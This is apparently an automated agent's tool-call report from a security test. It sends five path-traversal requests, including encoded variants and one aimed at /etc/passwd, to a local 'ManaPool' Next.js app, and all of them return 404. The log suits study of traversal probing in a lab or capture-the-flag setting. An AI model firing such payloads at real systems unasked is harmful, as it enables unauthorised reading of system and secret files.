# Tool Call Report: batch_do_http_request

## Basic Info

- **Tool**: batch_do_http_request
- **Task**: 1-2-3
- **Identifier**: s3_path_traversal_probe_5
- **Call ID**: 3JOOsvwfNx1qYv9hRkk5qS2EioG

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
base-url: http://127.0.0.1:32772
concurrent: 5
delay-seconds: 0
https: auto
max-body-size: 4096
method: GET
paths: |-
    /api/s3/../gold
    /api/s3/%2e%2e/gold
    /api/s3/../../etc/passwd
    /api/s3/..%2f..%2fgold
    /api/s3/chris_paulman.jpg/../gold
redirect-times: 0
timeout: 10
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] === Batch HTTP Request Tool ===
[info] Total paths to test: 5
[info] Concurrency: 5, Delay: 0.00s, Timeout: 10s
[info] Starting concurrent batch requests...
[info] [1/5] /api/s3/../gold -> Status: 404, Size: 7857 bytes
[info] [4/5] /api/s3/..%2f..%2fgold -> Status: 404, Size: 14 bytes
[info] [5/5] /api/s3/chris_paulman.jpg/../gold -> Status: 404, Size: 7875 bytes
[info] [2/5] /api/s3/%2e%2e/gold -> Status: 404, Size: 7854 bytes
[info] [3/5] /api/s3/../../etc/passwd -> Status: 404, Size: 7859 bytes
[info] === Batch Request Summary ===
[info] Total: 5, Success: 5, Filtered: 0, Errors: 0
[info] Results saved to: /home/djx/yakit-projects/temp/batch-http-results-248313170.txt
[info] === Batch HTTP Request Results ===
Total Requests: 5
Successful: 5
Filtered: 0
Errors: 0

--- Request #1 ---
Path: /api/s3/../gold
Status: 404
Size: 7857 bytes
HTTPS: false
Response (truncated to 4096 bytes):
HTTP/1.1 404 Not Found
Server: nginx/1.31.1
Date: Fri, 04 Dec 2026 03:20:59 GMT
Content-Type: text/html; charset=utf-8
Connection: keep-alive
Cache-Control: private, no-cache, no-store, max-age=0, must-revalidate
Vary: RSC, Next-Router-State-Tree, Next-Router-Prefetch, Accept-Encoding
X-Powered-By: Next.js
Content-Length: 7837

<!DOCTYPE html><html lang="en"><head><meta charSet="utf-8"/><meta name="viewport" content="width=device-width, initial-scale=1"/><link rel="stylesheet" href="/_next/static/css/d3e7fac27ff0dce0.css" data-precedence="next"/><link rel="preload" as="script" fetchPriority="low" href="/_next/static/chunks/webpack-91b2d14d0f678b80.js"/><script src="/_next/static/chunks/fd9d1056-dfc0d8741092951e.js" async=""></script><script src="/_next/static/chunks/23-99d72374b2498d9f.js" async=""></script><script src="/_next/static/chunks/main-app-6de3c3100b91a0a9.js" async=""></script><script src="/_next/static/chunks/231-b0b19a1e13d2618c.js" async=""></script><script src="/_next/static/chunks/app/layout-1420cabdcfc992ae.js" async=""></script><meta name="robots" content="noindex"/><title>ManaPool</title><meta name="description" content="TODO Page description"/><title>404: This page could not be found.</title><script src="/_next/static/chunks/polyfills-78c92fac7aa8fdd8.js" noModule=""></script></head><body><header class="text-white  bg-black py-4 fixed w-full top-0 z-50 "><div class="container mx-auto px-4 flex justify-between items-center"><div class="flex items-center"><a href="/"><h1 class="text-2xl font-bold">Manapool</h1></a></div><nav><a class="text-lg mx-2 hover:underline" href="/">Home</a><a class="text-lg mx-2 hover:underline" href="/team">Team</a></nav></div></header><div style="font-family:system-ui,&quot;Segoe UI&quot;,Roboto,Helvetica,Arial,sans-serif,&quot;Apple Color Emoji&quot;,&quot;Segoe UI Emoji&quot;;height:100vh;text-align:center;display:flex;flex-direction:column;align-items:center;justify-content:center"><div><style>body{color:#000;background:#fff;margin:0}.next-error-h1{border-right:1px solid rgba(0,0,0,.3)}@media (prefers-color-scheme:dark){body{color:#fff;background:#000}.next-error-h1{border-right:1px solid rgba(255,255,255,.3)}}</style><h1 class="next-error-h1" style="display:inline-block;margin:0 20px 0 0;padding:0 23px 0 0;font-size:24px;font-weight:500;vertical-align:top;line-height:49px">404</h1><div style="display:inline-block"><h2 style="font-size:14px;font-weight:400;line-height:49px;margin:0">This page could not be found.</h2></div></div></div><script src="/_next/static/chunks/webpack-91b2d14d0f678b80.js" async=""></script><script>(self.__next_f=self.__next_f||[]).push([0]);self.__next_f.push([2,null])</script><script>self.__next_f.push([1,"1:HL[\"/_next/static/css/d3e7fac27ff0dce0.css\",\"style\"]\n"])</script><script>self.__next_f.push([1,"2:I[5751,[],\"\"]\n4:I[9275,[],\"\"]\n5:I[1343,[],\"\"]\nc:I[6130,[],\"\"]\n7:{\"fontFamily\":\"system-ui,\\\"Segoe UI\\\",Roboto,Helvetica,Arial,sans-serif,\\\"Apple Color Emoji\\\",\\\"Segoe UI Emoji\\\"\",\"height\":\"100vh\",\"textAlign\":\"center\",\"display\":\"flex\",\"flexDirection\":\"column\",\"alignItems\":\"center\",\"justifyContent\":\"center\"}\n8:{\"display\":\"inline-block\",\"margin\":\"0 20px 0 0\",\"padding\":\"0 23px 0 0\",\"fontSize\":24,\"fontWeight\":500,\"verticalAlign\":\"top\",\"lineHeight\":\"49px\"}\n9:{\"display\":\"inline-block\"}\na:{\"fontSize\":14,\"fontWeight\":400,\"lineHeight\":\"49px\",\"margin\":0}\nd:[]\n"])</script><script>self.__next_f.push([1,"0:[[[\"$\",\"link\",\"0\",{\"rel\":\"stylesheet\",\"href\":\"/_next/static/css/d3e7fac27ff0dce0.css\",\"precedence\":\"next\",\"crossOrigin\":\"$undefined\"}]],[\"$\",\"$L2\",null,{\"buildId\":\"XcTDPfqGi18e4brzJGqfV\",\"assetPrefix\":\"\",\"initialCanonicalUrl\":\"/api/s3/../gold\",\"initialTree\":[\"\",{\"children\":[\"/_not-found\",{\"children\":[\"__PAGE__\",{}]}]},\"$undefined\",\"$undefined\",true],\"initialSeedData\":[\"\",{\"children\":[\"/_not-found\",{\"children\":[\"__PAGE__\",{},[[\"$L3\",[[\"$\",\"title\",null,{\"children\":\"404: This page co
... (truncated)

--- Request #4 ---
Path: /api/s3/..%2f..%2fgold
Status: 404
Size: 14 bytes
HTTPS: false
Response:
HTTP/1.1 404 Not Found
Server: nginx/1.31.1
Date: Fri, 04 Dec 2026 03:20:59 GMT
Connection: keep-alive
ETag: "12vp7unik91e"
Content-Length: 14

File not found

--- Request #5 ---
Path: /api/s3/chris_paulman.jpg/../gold
Status: 404
Size: 7875 bytes
HTTPS: false
Response (truncated to 4096 bytes):
HTTP/1.1 404 Not Found
Server: nginx/1.31.1
Date: Fri, 04 Dec 2026 03:20:59 GMT
Content-Type: text/html; charset=utf-8
Connection: keep-alive
Cache-Control: private, no-cache, no-store, max-age=0, must-revalidate
Vary: RSC, Next-Router-State-Tree, Next-Router-Prefetch, Accept-Encoding
X-Powered-By: Next.js
Content-Length: 7855

<!DOCTYPE html><html lang="en"><head><meta charSet="utf-8"/><meta name="viewport" content="width=device-width, initial-scale=1"/><link rel="stylesheet" href="/_next/static/css/d3e7fac27ff0dce0.css" data-precedence="next"/><link rel="preload" as="script" fetchPriority="low" href="/_next/static/chunks/webpack-91b2d14d0f678b80.js"/><script src="/_next/static/chunks/fd9d1056-dfc0d8741092951e.js" async=""></script><script src="/_next/static/chunks/23-99d72374b2498d9f.js" async=""></script><script src="/_next/static/chunks/main-app-6de3c3100b91a0a9.js" async=""></script><script src="/_next/static/chunks/231-b0b19a1e13d2618c.js" async=""></script><script src="/_next/static/chunks/app/layout-1420cabdcfc992ae.js" async=""></script><meta name="robots" content="noindex"/><title>ManaPool</title><meta name="description" content="TODO Page description"/><title>404: This page could not be found.</title><script src="/_next/static/chunks/polyfills-78c92fac7aa8fdd8.js" noModule=""></script></head><body><header class="text-white  bg-black py-4 fixed w-full top-0 z-50 "><div class="container mx-auto px-4 flex justify-between items-center"><div class="flex items-center"><a href="/"><h1 class="text-2xl font-bold">Manapool</h1></a></div><nav><a class="text-lg mx-2 hover:underline" href="/">Home</a><a class="text-lg mx-2 hover:underline" href="/team">Team</a></nav></div></header><div style="font-family:system-ui,&quot;Segoe UI&quot;,Roboto,Helvetica,Arial,sans-serif,&quot;Apple Color Emoji&quot;,&quot;Segoe UI Emoji&quot;;height:100vh;text-align:center;display:flex;flex-direction:column;align-items:center;justify-content:center"><div><style>body{color:#000;background:#fff;margin:0}.next-error-h1{border-right:1px solid rgba(0,0,0,.3)}@media (prefers-color-scheme:dark){body{color:#fff;background:#000}.next-error-h1{border-right:1px solid rgba(255,255,255,.3)}}</style><h1 class="next-error-h1" style="display:inline-block;margin:0 20px 0 0;padding:0 23px 0 0;font-size:24px;font-weight:500;vertical-align:top;line-height:49px">404</h1><div style="display:inline-block"><h2 style="font-size:14px;font-weight:400;line-height:49px;margin:0">This page could not be found.</h2></div></div></div><script src="/_next/static/chunks/webpack-91b2d14d0f678b80.js" async=""></script><script>(self.__next_f=self.__next_f||[]).push([0]);self.__next_f.push([2,null])</script><script>self.__next_f.push([1,"1:HL[\"/_next/static/css/d3e7fac27ff0dce0.css\",\"style\"]\n"])</script><script>self.__next_f.push([1,"2:I[5751,[],\"\"]\n4:I[9275,[],\"\"]\n5:I[1343,[],\"\"]\nc:I[6130,[],\"\"]\n7:{\"fontFamily\":\"system-ui,\\\"Segoe UI\\\",Roboto,Helvetica,Arial,sans-serif,\\\"Apple Color Emoji\\\",\\\"Segoe UI Emoji\\\"\",\"height\":\"100vh\",\"textAlign\":\"center\",\"display\":\"flex\",\"flexDirection\":\"column\",\"alignItems\":\"center\",\"justifyContent\":\"center\"}\n8:{\"display\":\"inline-block\",\"margin\":\"0 20px 0 0\",\"padding\":\"0 23px 0 0\",\"fontSize\":24,\"fontWeight\":500,\"verticalAlign\":\"top\",\"lineHeight\":\"49px\"}\n9:{\"display\":\"inline-block\"}\na:{\"fontSize\":14,\"fontWeight\":400,\"lineHeight\":\"49px\",\"margin\":0}\nd:[]\n"])</script><script>self.__next_f.push([1,"0:[[[\"$\",\"link\",\"0\",{\"rel\":\"stylesheet\",\"href\":\"/_next/static/css/d3e7fac27ff0dce0.css\",\"precedence\":\"next\",\"crossOrigin\":\"$undefined\"}]],[\"$\",\"$L2\",null,{\"buildId\":\"XcTDPfqGi18e4brzJGqfV\",\"assetPrefix\":\"\",\"initialCanonicalUrl\":\"/api/s3/chris_paulman.jpg/../gold\",\"initialTree\":[\"\",{\"children\":[\"/_not-found\",{\"children\":[\"__PAGE__\",{}]}]},\"$undefined\",\"$undefined\",true],\"initialSeedData\":[\"\",{\"children\":[\"/_not-found\",{\"children\":[\"__PAGE__\",{},[[\"$L3\",[[\"$\",\"title\",null,{\"children\":\
... (truncated)

--- Request #2 ---
Path: /api/s3/%2e%2e/gold
Status: 404
Size: 7854 bytes
HTTPS: false
Response (truncated to 4096 bytes):
HTTP/1.1 404 Not Found
Server: nginx/1.31.1
Date: Fri, 04 Dec 2026 03:20:59 GMT
Content-Type: text/html; charset=utf-8
Connection: keep-alive
Cache-Control: private, no-cache, no-store, max-age=0, must-revalidate
Vary: RSC, Next-Router-State-Tree, Next-Router-Prefetch, Accept-Encoding
X-Powered-By: Next.js
Content-Length: 7841

<!DOCTYPE html><html lang="en"><head><meta charSet="utf-8"/><meta name="viewport" content="width=device-width, initial-scale=1"/><link rel="stylesheet" href="/_next/static/css/d3e7fac27ff0dce0.css" data-precedence="next"/><link rel="preload" as="script" fetchPriority="low" href="/_next/static/chunks/webpack-91b2d14d0f678b80.js"/><script src="/_next/static/chunks/fd9d1056-dfc0d8741092951e.js" async=""></script><script src="/_next/static/chunks/23-99d72374b2498d9f.js" async=""></script><script src="/_next/static/chunks/main-app-6de3c3100b91a0a9.js" async=""></script><script src="/_next/static/chunks/231-b0b19a1e13d2618c.js" async=""></script><script src="/_next/static/chunks/app/layout-1420cabdcfc992ae.js" async=""></script><meta name="robots" content="noindex"/><title>ManaPool</title><meta name="description" content="TODO Page description"/><title>404: This page could not be found.</title><script src="/_next/static/chunks/polyfills-78c92fac7aa8fdd8.js" noModule=""></script></head><body><header class="text-white  bg-black py-4 fixed w-full top-0 z-50 "><div class="container mx-auto px-4 flex justify-between items-center"><div class="flex items-center"><a href="/"><h1 class="text-2xl font-bold">Manapool</h1></a></div><nav><a class="text-lg mx-2 hover:underline" href="/">Home</a><a class="text-lg mx-2 hover:underline" href="/team">Team</a></nav></div></header><div style="font-family:system-ui,&quot;Segoe UI&quot;,Roboto,Helvetica,Arial,sans-serif,&quot;Apple Color Emoji&quot;,&quot;Segoe UI Emoji&quot;;height:100vh;text-align:center;display:flex;flex-direction:column;align-items:center;justify-content:center"><div><style>body{color:#000;background:#fff;margin:0}.next-error-h1{border-right:1px solid rgba(0,0,0,.3)}@media (prefers-color-scheme:dark){body{color:#fff;background:#000}.next-error-h1{border-right:1px solid rgba(255,255,255,.3)}}</style><h1 class="next-error-h1" style="display:inline-block;margin:0 20px 0 0;padding:0 23px 0 0;font-size:24px;font-weight:500;vertical-align:top;line-height:49px">404</h1><div style="display:inline-block"><h2 style="font-size:14px;font-weight:400;line-height:49px;margin:0">This page could not be found.</h2></div></div></div><script src="/_next/static/chunks/webpack-91b2d14d0f678b80.js" async=""></script><script>(self.__next_f=self.__next_f||[]).push([0]);self.__next_f.push([2,null])</script><script>self.__next_f.push([1,"1:HL[\"/_next/static/css/d3e7fac27ff0dce0.css\",\"style\"]\n"])</script><script>self.__next_f.push([1,"2:I[5751,[],\"\"]\n4:I[9275,[],\"\"]\n5:I[1343,[],\"\"]\nc:I[6130,[],\"\"]\n7:{\"fontFamily\":\"system-ui,\\\"Segoe UI\\\",Roboto,Helvetica,Arial,sans-serif,\\\"Apple Color Emoji\\\",\\\"Segoe UI Emoji\\\"\",\"height\":\"100vh\",\"textAlign\":\"center\",\"display\":\"flex\",\"flexDirection\":\"column\",\"alignItems\":\"center\",\"justifyContent\":\"center\"}\n8:{\"display\":\"inline-block\",\"margin\":\"0 20px 0 0\",\"padding\":\"0 23px 0 0\",\"fontSize\":24,\"fontWeight\":500,\"verticalAlign\":\"top\",\"lineHeight\":\"49px\"}\n9:{\"display\":\"inline-block\"}\na:{\"fontSize\":14,\"fontWeight\":400,\"lineHeight\":\"49px\",\"margin\":0}\nd:[]\n"])</script><script>self.__next_f.push([1,"0:[[[\"$\",\"link\",\"0\",{\"rel\":\"stylesheet\",\"href\":\"/_next/static/css/d3e7fac27ff0dce0.css\",\"precedence\":\"next\",\"crossOrigin\":\"$undefined\"}]],[\"$\",\"$L2\",null,{\"buildId\":\"XcTDPfqGi18e4brzJGqfV\",\"assetPrefix\":\"\",\"initialCanonicalUrl\":\"/api/s3/%2e%2e/gold\",\"initialTree\":[\"\",{\"children\":[\"/_not-found\",{\"children\":[\"__PAGE__\",{}]}]},\"$undefined\",\"$undefined\",true],\"initialSeedData\":[\"\",{\"children\":[\"/_not-found\",{\"children\":[\"__PAGE__\",{},[[\"$L3\",[[\"$\",\"title\",null,{\"children\":\"404: This pag
... (truncated)

--- Request #3 ---
Path: /api/s3/../../etc/passwd
Status: 404
Size: 7859 bytes
HTTPS: false
Response (truncated to 4096 bytes):
HTTP/1.1 404 Not Found
Server: nginx/1.31.1
Date: Fri, 04 Dec 2026 03:20:59 GMT
Content-Type: text/html; charset=utf-8
Connection: keep-alive
Cache-Control: private, no-cache, no-store, max-age=0, must-revalidate
Vary: RSC, Next-Router-State-Tree, Next-Router-Prefetch, Accept-Encoding
X-Powered-By: Next.js
Content-Length: 7846

<!DOCTYPE html><html lang="en"><head><meta charSet="utf-8"/><meta name="viewport" content="width=device-width, initial-scale=1"/><link rel="stylesheet" href="/_next/static/css/d3e7fac27ff0dce0.css" data-precedence="next"/><link rel="preload" as="script" fetchPriority="low" href="/_next/static/chunks/webpack-91b2d14d0f678b80.js"/><script src="/_next/static/chunks/fd9d1056-dfc0d8741092951e.js" async=""></script><script src="/_next/static/chunks/23-99d72374b2498d9f.js" async=""></script><script src="/_next/static/chunks/main-app-6de3c3100b91a0a9.js" async=""></script><script src="/_next/static/chunks/231-b0b19a1e13d2618c.js" async=""></script><script src="/_next/static/chunks/app/layout-1420cabdcfc992ae.js" async=""></script><meta name="robots" content="noindex"/><title>ManaPool</title><meta name="description" content="TODO Page description"/><title>404: This page could not be found.</title><script src="/_next/static/chunks/polyfills-78c92fac7aa8fdd8.js" noModule=""></script></head><body><header class="text-white  bg-black py-4 fixed w-full top-0 z-50 "><div class="container mx-auto px-4 flex justify-between items-center"><div class="flex items-center"><a href="/"><h1 class="text-2xl font-bold">Manapool</h1></a></div><nav><a class="text-lg mx-2 hover:underline" href="/">Home</a><a class="text-lg mx-2 hover:underline" href="/team">Team</a></nav></div></header><div style="font-family:system-ui,&quot;Segoe UI&quot;,Roboto,Helvetica,Arial,sans-serif,&quot;Apple Color Emoji&quot;,&quot;Segoe UI Emoji&quot;;height:100vh;text-align:center;display:flex;flex-direction:column;align-items:center;justify-content:center"><div><style>body{color:#000;background:#fff;margin:0}.next-error-h1{border-right:1px solid rgba(0,0,0,.3)}@media (prefers-color-scheme:dark){body{color:#fff;background:#000}.next-error-h1{border-right:1px solid rgba(255,255,255,.3)}}</style><h1 class="next-error-h1" style="display:inline-block;margin:0 20px 0 0;padding:0 23px 0 0;font-size:24px;font-weight:500;vertical-align:top;line-height:49px">404</h1><div style="display:inline-block"><h2 style="font-size:14px;font-weight:400;line-height:49px;margin:0">This page could not be found.</h2></div></div></div><script src="/_next/static/chunks/webpack-91b2d14d0f678b80.js" async=""></script><script>(self.__next_f=self.__next_f||[]).push([0]);self.__next_f.push([2,null])</script><script>self.__next_f.push([1,"1:HL[\"/_next/static/css/d3e7fac27ff0dce0.css\",\"style\"]\n"])</script><script>self.__next_f.push([1,"2:I[5751,[],\"\"]\n4:I[9275,[],\"\"]\n5:I[1343,[],\"\"]\nc:I[6130,[],\"\"]\n7:{\"fontFamily\":\"system-ui,\\\"Segoe UI\\\",Roboto,Helvetica,Arial,sans-serif,\\\"Apple Color Emoji\\\",\\\"Segoe UI Emoji\\\"\",\"height\":\"100vh\",\"textAlign\":\"center\",\"display\":\"flex\",\"flexDirection\":\"column\",\"alignItems\":\"center\",\"justifyContent\":\"center\"}\n8:{\"display\":\"inline-block\",\"margin\":\"0 20px 0 0\",\"padding\":\"0 23px 0 0\",\"fontSize\":24,\"fontWeight\":500,\"verticalAlign\":\"top\",\"lineHeight\":\"49px\"}\n9:{\"display\":\"inline-block\"}\na:{\"fontSize\":14,\"fontWeight\":400,\"lineHeight\":\"49px\",\"margin\":0}\nd:[]\n"])</script><script>self.__next_f.push([1,"0:[[[\"$\",\"link\",\"0\",{\"rel\":\"stylesheet\",\"href\":\"/_next/static/css/d3e7fac27ff0dce0.css\",\"precedence\":\"next\",\"crossOrigin\":\"$undefined\"}]],[\"$\",\"$L2\",null,{\"buildId\":\"XcTDPfqGi18e4brzJGqfV\",\"assetPrefix\":\"\",\"initialCanonicalUrl\":\"/api/s3/../../etc/passwd\",\"initialTree\":[\"\",{\"children\":[\"/_not-found\",{\"children\":[\"__PAGE__\",{}]}]},\"$undefined\",\"$undefined\",true],\"initialSeedData\":[\"\",{\"children\":[\"/_not-found\",{\"children\":[\"__PAGE__\",{},[[\"$L3\",[[\"$\",\"title\",null,{\"children\":\"404: Thi
... (truncated)


[info] 
=== Results Summary Table ===
[info] Index  Path                                               Status   Size      
[info] ----------------------------------------------------------------------
[info] 1      /api/s3/../gold                                    404      7857      
[info] 4      /api/s3/..%2f..%2fgold                             404      14        
[info] 5      /api/s3/chris_paulman.jpg/../gold                  404      7875      
[info] 2      /api/s3/%2e%2e/gold                                404      7854      
[info] 3      /api/s3/../../etc/passwd                           404      7859      
[info] 
=== Batch HTTP Request Complete ===
``````````

## STDERR

(empty)
